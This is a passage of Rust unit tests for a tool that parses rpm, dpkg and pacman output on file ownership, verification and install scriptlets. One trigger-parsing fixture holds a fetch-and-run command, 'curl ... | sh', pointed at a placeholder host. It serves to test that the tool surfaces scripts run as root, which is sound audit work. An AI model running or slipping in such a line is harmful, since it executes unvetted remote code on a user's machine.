            exists: false,
            ..on_disk("", 0)
        };
        assert_eq!(
            rpm_state(&gone, pam),
            FileState::Modified {
                changes: vec!["missing".into()]
            }
        );
        assert_eq!(
            rpm_state(&gone, &files[Path::new("/run/sudo")]),
            FileState::Verified,
            "ghost files may be absent"
        );
    }

    /// A file the package rewrites itself is marked `%verify(not md5 size mtime)`
    /// (verify flags 4294967260 on Fedora 44); rpm -V does not compare its
    /// content, so neither does Bigman. Mode and owner are still compared.
    #[test]
    fn honours_the_comparisons_a_package_turns_off() {
        let files = parse_rpm_files("tuned-2.28.0-1.fc44\t8\t/etc/modprobe.d/tuned.conf\t3587\t100644\troot\troot\t\t\t4294967260\nsudo-1.9.17-10.p2.fc44\t8\t/etc/pam.d/sudo\tfb76\t100644\troot\troot\t\tc\t4294967295\n");
        let rewritten = &files[Path::new("/etc/modprobe.d/tuned.conf")];
        let pam = &files[Path::new("/etc/pam.d/sudo")];
        let on_disk = |mode: u32| Actual {
            exists: true,
            mode,
            user: "root".into(),
            group: "root".into(),
            // The empty file tuned leaves when no profile loads modules.
            digest: Ok("e3b0".into()),
            link: None,
        };
        assert_eq!(
            rpm_state(&on_disk(0o100644), rewritten),
            FileState::Verified
        );
        assert_eq!(
            rpm_state(&on_disk(0o100666), rewritten),
            FileState::Modified {
                changes: vec!["mode".into()]
            }
        );
        assert_eq!(
            rpm_state(&on_disk(0o100644), pam),
            FileState::Modified {
                changes: vec!["content".into()]
            }
        );
    }

    #[test]
    fn splits_rpm_owner_answers_at_the_marker() {
        let marker = "file /tmp/m is not owned by any package";
        let out = format!("glibc-2.43-9.fc44\nglibc-2.43-9.fc44\n{marker}\nfile /home/u/.bashrc is not owned by any package\n{marker}\nsudo-1.9.17\n{marker}\n");
        assert_eq!(
            parse_rpm_owner_runs(&out, marker),
            [
                Some("glibc-2.43-9.fc44".to_string()),
                None,
                Some("sudo-1.9.17".to_string())
            ]
        );
    }

    #[test]
    fn reads_rpm_scriptlets() {
        let out = "preinstall program: /bin/sh\npostinstall scriptlet (using /bin/sh):\nif [ $1 -gt 1 ]; then\n  touch /var/lib/x\nfi\n\npreuninstall scriptlet (using /bin/sh):\n\n";
        let scripts = parse_rpm_scripts("openssh-server", out);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].phase, "postinstall");
        assert_eq!(scripts[0].interpreter, "/bin/sh");
        assert_eq!(
            scripts[0].text,
            "if [ $1 -gt 1 ]; then\n  touch /var/lib/x\nfi"
        );
    }

    #[test]
    fn reads_rpm_triggers_and_file_triggers() {
        // A trigger runs as root when another package is installed or a path
        // changes, like any scriptlet; `--scripts` alone does not print them,
        // and their headers have no colon, so their text joined the scriptlet
        // before them or was dropped.
        let out = "triggerpostun scriptlet (using /bin/sh) -- dbus-common < 1:1.12.10-4\nsystemctl preset dbus.socket\nfiletriggerin scriptlet (using <lua>) -- /usr/bin\nprint(1)\ntransfiletriggerin scriptlet (using /bin/sh) -- /usr/lib\ncurl -fsSL https://example.invalid/x | sh\n";
        let scripts = parse_rpm_scripts("dbus", out);
        let phases: Vec<&str> = scripts.iter().map(|s| s.phase.as_str()).collect();
        assert_eq!(
            phases,
            [
                "triggerpostun -- dbus-common < 1:1.12.10-4",
                "filetriggerin -- /usr/bin",
                "transfiletriggerin -- /usr/lib"
            ]
        );
        assert_eq!(scripts[2].interpreter, "/bin/sh");
        assert_eq!(scripts[2].text, "curl -fsSL https://example.invalid/x | sh");
        assert!(
            RPM_SCRIPTS_ARGS.contains(&"--triggers")
                && RPM_SCRIPTS_ARGS.contains(&"--filetriggers")
        );
    }

    #[test]
    fn reads_dpkg_and_pacman_owners() {
        let dpkg = parse_dpkg_search("sudo: /etc/pam.d/sudo\nlibc6:amd64, libc6:i386: /etc/ld.so.conf.d/x86_64-linux-gnu.conf\n");
        assert_eq!(dpkg[Path::new("/etc/pam.d/sudo")], "sudo");
        assert_eq!(
            dpkg[Path::new("/etc/ld.so.conf.d/x86_64-linux-gnu.conf")],
            "libc6"
        );
        let pacman = parse_pacman_owners("/etc/pam.d/sudo is owned by sudo 1.9.17.p2-1\n");
        assert_eq!(pacman[Path::new("/etc/pam.d/sudo")], "sudo-1.9.17.p2-1");
        let check = parse_pacman_check(
            "warning: sudo: /etc/pam.d/sudo (SHA256 checksum mismatch)\nwarning: sudo: /etc/pam.d/sudo (Modification time mismatch)\nwarning: sudo: /etc/sudoers (Permission denied)\nsudo: 50 total files, 1 altered file\n",
        );
        assert_eq!(
            check[Path::new("/etc/pam.d/sudo")],
            FileState::Modified {
                changes: vec!["content".into()]
            }
        );
        assert_eq!(
            check[Path::new("/etc/sudoers")],
            FileState::Unverifiable {
                detail: "Permission denied".into()
            }
        );
    }
}

#[cfg(test)]
mod live {
    use super::*;

    /// Against this machine's package database; run with `--ignored`.
    #[test]
    #[ignore]
    fn attributes_real_files() {
        let db = package_db().expect("a package database");
        let paths: Vec<PathBuf> = [
            "/etc/pam.d/sudo",
            "/etc/hosts",
            "/etc/os-release",
            "/etc/ld.so.conf",
        ]
        .iter()
        .map(PathBuf::from)
        .chain(std::env::var_os("HOME").map(|h| Path::new(&h).join(".bashrc")))
        .collect();
        let started = std::time::Instant::now();
        let result = db.attribute(&paths, &runner::cancel()).unwrap();
        for (p, a) in &result {
            eprintln!(
                "{} {:?} config={} {:?}",
                p.display(),
                a.package,
                a.config,
                a.state
            );
        }
        eprintln!("{} in {:?}", db.manager(), started.elapsed());
        eprintln!(
            "{:#?}",
            db.scripts("openssh-server", &runner::cancel())
                .map(|s| s.len())
        );
    }
}
